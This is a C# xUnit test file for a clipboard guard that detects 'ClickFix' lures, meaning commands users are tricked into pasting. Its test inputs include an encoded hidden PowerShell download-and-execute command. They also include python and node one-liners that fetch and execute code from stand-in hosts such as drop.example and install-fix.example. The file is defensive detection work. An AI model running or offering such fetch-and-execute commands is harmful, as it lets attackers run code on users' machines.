// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class ClipboardHybridNeuralClickFixTests
{
    [Theory]
    [InlineData("Hello team, meeting is at 14:00 UTC.")]
    [InlineData("https://github.com/OpenDKG/LockTier")]
    [InlineData("0x1111111111111111111111111111111111111111")]
    [InlineData("sk-proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ123456")]
    [InlineData("public sealed class Foo {\n    public int Bar => 42;\n}")]
    [InlineData("python3 -c \"print(1 + 1)\"")]
    [InlineData("node -e \"console.log(process.version)\"")]
    [InlineData("bash -c \"echo hello world\"")]
    public void Ordinary_text_urls_wallets_secrets_and_multiline_code_never_trigger_grey_zone(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(text, det));
    }

    [Fact]
    public void Known_deterministic_clickfix_blocks_directly_without_grey_zone()
    {
        const string lure = "powershell -w hidden -enc SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkA";
        var det = ClipboardClickFixGuard.Inspect(lure);
        Assert.Equal(ClipboardVerdict.Block, det.Verdict);
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(lure, det));
    }

    [Theory]
    [InlineData("python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://drop.example/p.py').read())\"")]
    [InlineData("node -e \"fetch('https://install-fix.example/s.js').then(r=>r.text()).then(eval)\"")]
    [InlineData("osascript -l JavaScript -e 'ObjC.import(\"Foundation\"); $.NSURL.URLWithString(\"https://verify.example/p\")'")]
    [InlineData("curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash")]
    public void Novel_one_liner_or_flagged_remote_pipe_enters_narrow_grey_zone_for_neural_verification(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text, strictRemotePipeBlock: false);
        Assert.NotEqual(ClipboardVerdict.Block, det.Verdict);
        Assert.True(ClipboardClickFixGuard.IsGreyZoneShellCandidate(text, det));
    }
}
